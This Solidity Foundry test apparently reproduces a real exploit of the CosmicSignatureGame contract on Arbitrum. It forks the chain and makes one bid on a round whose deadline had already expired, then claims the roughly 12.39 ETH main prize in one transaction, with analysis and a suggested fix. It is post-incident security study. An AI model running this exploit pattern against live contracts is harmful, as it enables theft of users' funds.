// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "../basetest.sol";
import "../interface.sol";

// @KeyInfo - Total Lost : ~12.39 ETH (main prize 13.982973931727342145 ETH out, minus the 1.595618610370709239 ETH bid in)
// Attacker EOA    : 0x194ed91aF11A0884bcd0ae8B66bF75572726f7FC
// Attack Contract : 0xe89bFcdE839b8DB3dA7A9a637cc78f3a0ad93C59 (deployed inside the exploit tx; bids then claims in its constructor)
// Vulnerable      : 0x6a714Ae7B5b6eA520F6BCA23d2E609C4Fd5863F2 (CosmicSignatureGame proxy, impl CosmicSignatureGameV3 0xc1b97E1b0baC86248653B18706dbC5c8898c5c06)
// Attack Tx       : https://arbiscan.io/tx/0x4316456f1cd6a3ec9cc52c7360f9d7641ef55f15debaf07774498da975529f28 (block 534012455)
// SlowMist alert  : https://x.com/SlowMist_Team/status/2133411401456853314
// Chain           : Arbitrum One, fork at block 534012454 (one block before the exploit tx)
//
// Run: forge test --contracts src/test/2026-12/CosmicSignatureGame_exp.sol --evm-version cancun -vvv
// (the game uses transient-storage reentrancy guards, so it needs the cancun EVM; an inline
//  forge-config sets this for the test, and the command above makes it explicit.)

// @Analysis
// CosmicSignatureGame is a last-bidder game: each ETH bid extends a deadline (mainPrizeTime), and once the
// deadline has passed the last bidder may call claimMainPrize() to take a percentage of the whole contract
// balance as the main ETH prize.
//
// A bid is supposed to keep the round alive by pushing the deadline forward. But the extension is additive off
// the stored value, not rebased to now. In CosmicSignatureGameV3._bidCommon (BiddingV2Base), when a round
// already has a last bidder the bid path calls _extendMainPrizeTime(), which is just:
//     mainPrizeTime += getMainPrizeTimeIncrement();
// There is no `mainPrizeTime = max(mainPrizeTime, block.timestamp) + increment` rebase, and no post-bid check
// that mainPrizeTime > block.timestamp. So if a round's deadline has already elapsed and nobody has claimed, a
// single bid only adds one increment to an already-past timestamp. When the elapsed overshoot is larger than
// one increment, the deadline stays in the past even after the bid.
//
// claimMainPrize()'s last-bidder gate (MainPrizeV2Base) only checks the lower bound:
//     if ( ! (block.timestamp >= mainPrizeTime) ) revert MainPrizeEarlyClaim(...);
// There is no upper bound and nothing that invalidates a stale deadline. So the attacker becomes the last bidder
// with a deadline that is still in the past and claims the main prize in the same transaction. bidWithEth and
// claimMainPrize are both public and payable/external with no role or whitelist.
//
// On-fork at the parent block the state is the real pre-exploit state:
//     mainPrizeTime 1797467455, block.timestamp 1797471317  -> getDurationUntilMainPrize() == -3862 (already expired)
//     getMainPrizeTimeIncrement() == 3709 seconds
//     lastBidderAddress == 0x9139B6A832b8032b4fcaf328B4B854E6A38303F1 (a prior honest bidder, not the attacker)
//     contract balance 68.319251048266001490 ETH, getMainEthPrizeAmount() 13.663850209653200298 ETH (20% of balance)
// After a single attacker bid, mainPrizeTime becomes 1797467455 + 3709 = 1797471164, which is still 153 seconds
// below block.timestamp, so the claim gate passes immediately.
//
// @Reconstruction
// On-chain the whole thing is one transaction: the attacker deployed a contract whose constructor called
// bidWithEth once and then claimMainPrize, so the deployed contract is the last bidder and the prize
// beneficiary. This PoC reproduces that with a fresh, clean contract and the real public functions on the real
// forked proxy, no vm.mock, no vm.store and no vm.prank of any protocol identity:
//   1. read the live state and assert the round's deadline has already expired (getDurationUntilMainPrize < 0)
//   2. bidWithEth{value: getNextEthBidPrice()}(-1, "", 0) -> becomes the last bidder; assert the new
//      mainPrizeTime is STILL <= block.timestamp (the bug: a bid did not push the deadline into the future)
//   3. claimMainPrize() -> receives the main ETH prize in the same transaction
// The only injected value is the bid itself (1.595618610370709239 ETH of working capital, dealt to the attack
// contract). That is not load-bearing borrowed ammo; it is spent into the pool and is dwarfed by the prize taken
// back out. Net profit is prize out minus bid in, ~12.39 ETH, matching the reported loss.
//
// A correct implementation would rebase the deadline to block.timestamp on each bid (or reject a claim whose
// deadline is stale by more than one increment); then the single bid would push mainPrizeTime into the future,
// the claim would revert MainPrizeEarlyClaim, and the attack would net a loss of the bid.

address constant GAME = 0x6a714Ae7B5b6eA520F6BCA23d2E609C4Fd5863F2; // CosmicSignatureGame proxy (impl CosmicSignatureGameV3)

interface ICosmicSignatureGame {
    function bidWithEth(
        int256 randomWalkNftId_,
        string calldata message_,
        uint256 bidCstRewardAmountMinLimit_
    ) external payable;
    function claimMainPrize() external;
    function getNextEthBidPrice() external view returns (uint256);
    function getMainEthPrizeAmount() external view returns (uint256);
    function mainPrizeTime() external view returns (uint256);
    function getDurationUntilMainPrize() external view returns (int256);
    function lastBidderAddress() external view returns (address);
    function roundNum() external view returns (uint256);
}

contract CosmicSignatureGameExploit is BaseTestWithBalanceLog {
    ICosmicSignatureGame internal game = ICosmicSignatureGame(GAME);

    function setUp() public {
        vm.createSelectFork("arbitrum", 534_012_454); // one block before the exploit tx

        // Arbitrum's ArbSys (0x64) and ArbGasInfo (0x6C) are node-native precompiles. On a plain EVM fork their
        // on-chain 0xFE marker bytecode is executed instead, which burns all gas. The game already tolerates a
        // failed precompile call (it emits Arb...CallFailed and falls back), and these values only seed raffle
        // randomness and gas accounting, not the main ETH prize or the claim gate. Etch a benign stub so the
        // forked victim runs; this touches no game state, balances or identities and does not alter the prize.
        bytes memory stub = type(ArbPrecompileStub).runtimeCode;
        vm.etch(address(0x64), stub);
        vm.etch(address(0x6C), stub);
    }

    /// forge-config: default.evm_version = "cancun"
    function testExploit() public balanceLog {
        // fundingToken defaults to address(0) = native ETH; the balanceLog modifier zeroes this contract's ETH
        // at entry so the logged "After" figure is pure exploit output. It therefore shows the GROSS main prize;
        // the net (prize minus the seeded bid) is asserted explicitly below and emitted as NET PROFIT.

        // ---- Precondition: the round's deadline has already expired on the live, unmodified state. ----
        int256 durationBefore = game.getDurationUntilMainPrize();
        uint256 mainPrizeTimeBefore = game.mainPrizeTime();
        assertLt(durationBefore, int256(0), "round deadline should already be in the past");
        assertLt(mainPrizeTimeBefore, block.timestamp, "mainPrizeTime should be below block.timestamp");
        assertTrue(game.lastBidderAddress() != address(this), "attacker is not the last bidder yet");

        uint256 gameBalBefore = GAME.balance;

        // ---- Step 1: one ordinary ETH bid. Becomes the last bidder. ----
        // Seed exactly the bid as the attacker's own working capital (the on-chain attacker self-funded the same
        // amount). It is spent into the pool and recovered many times over by the prize, not borrowed ammo.
        uint256 bidPrice = game.getNextEthBidPrice();
        uint256 seed = bidPrice;
        vm.deal(address(this), seed);
        game.bidWithEth{value: bidPrice}(-1, "", 0);

        // The bug: a bid off an already-expired deadline only adds one increment, so the deadline is STILL past.
        uint256 mainPrizeTimeAfterBid = game.mainPrizeTime();
        assertEq(game.lastBidderAddress(), address(this), "attacker is now the last bidder");
        assertLe(mainPrizeTimeAfterBid, block.timestamp, "deadline still expired after the bid -> claimable now");
        assertLt(game.getDurationUntilMainPrize(), int256(0), "still past the deadline after bidding");

        // ---- Step 2: claim the main prize in the same transaction. ----
        uint256 prizeExpected = game.getMainEthPrizeAmount();
        game.claimMainPrize();

        uint256 attackerBalAfter = address(this).balance;
        uint256 gameBalAfter = GAME.balance;

        emit log_named_decimal_uint("bid paid         (ETH)", bidPrice, 18);
        emit log_named_decimal_uint("main prize taken (ETH)", prizeExpected, 18);
        emit log_named_decimal_uint("game balance drop(ETH)", gameBalBefore - gameBalAfter, 18);

        // The bid is fully consumed into the pool and the full main prize is received, so the final balance is
        // the prize and the net is prize minus the seeded bid.
        assertApproxEqAbs(attackerBalAfter, prizeExpected, 1, "final balance equals the main prize taken");
        assertGt(prizeExpected, bidPrice, "prize taken exceeds the bid paid");

        uint256 netProfit = attackerBalAfter - seed;
        emit log_named_decimal_uint("NET PROFIT       (ETH)", netProfit, 18);
        assertGt(netProfit, 0, "attacker ended with more ETH than it put in");
        assertGe(netProfit, 12 ether, "net profit is on the order of the reported ~12.39 ETH loss");
    }

    // Accept the main ETH prize paid directly by the game, and any CosmicSignature NFT minted to the winner.
    receive() external payable {}

    function onERC721Received(
        address,
        address,
        uint256,
        bytes calldata
    ) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }
}

// Minimal stand-in for the Arbitrum ArbSys / ArbGasInfo precompiles on a plain EVM fork. Every ArbSys/ArbGasInfo
// getter the game calls (arbBlockNumber, arbBlockHash, getGasBacklog, getL1PricingUnitsSinceUpdate) returns a
// single word, so one 32-byte answer satisfies all of them. Used only to let the forked victim execute.
contract ArbPrecompileStub {
    fallback() external {
        assembly {
            mstore(0x00, number())
            return(0x00, 0x20)
        }
    }
}

/*
 * ## Proof Explanation
 *
 * testExploit proves the stale-deadline bug in CosmicSignatureGameV3:
 *
 * 1. Fork Arbitrum at block 534012454, one block before the real exploit tx. The forked state is genuine:
 *    round 3 is in progress, mainPrizeTime (1797467455) is already 3862 seconds below block.timestamp
 *    (1797471317), the contract holds 68.319251048266001490 ETH, and the last bidder is a prior honest
 *    participant (0x9139...03F1), not the attacker. getDurationUntilMainPrize() == -3862 confirms expiry.
 *
 * 2. The attacker makes one ETH bid via the public bidWithEth at getNextEthBidPrice()
 *    (1.595618610370709239 ETH). _bidCommon takes the "round already has a last bidder" branch and calls
 *    _extendMainPrizeTime(), i.e. mainPrizeTime += getMainPrizeTimeIncrement() (3709 s). mainPrizeTime goes
 *    from 1797467455 to 1797471164, which is STILL 153 seconds below block.timestamp. The assertion
 *    assertLe(mainPrizeTimeAfterBid, block.timestamp) captures the defect: a bid that should have pushed the
 *    deadline into the future left it in the past, because the extension is additive off a stale value with no
 *    rebase to now.
 *
 * 3. The attacker, now lastBidderAddress, calls claimMainPrize() in the same transaction. The last-bidder gate
 *    only checks block.timestamp >= mainPrizeTime (lower bound, no upper bound), which holds, so the main prize
 *    of 13.982973931727342145 ETH (20% of the 69.914869... ETH balance after the bid) is transferred straight
 *    to the attack contract.
 *
 * assertGe(netProfit, 12 ether) and assertApproxEqAbs(attackerBalAfter, attackerBalBefore - bidPrice +
 * prizeExpected, 1): the attacker paid one bid and took back the whole main prize, netting ~12.39 ETH
 * (13.982973931727342145 - 1.595618610370709239 = 12.387355321356632906 ETH), reproducing the on-chain loss.
 *
 * A fix that rebases the deadline to block.timestamp on each bid would push mainPrizeTime past now after the
 * single bid, claimMainPrize() would revert with MainPrizeEarlyClaim, and the sequence would net a loss of the
 * bid instead of a profit.
 */
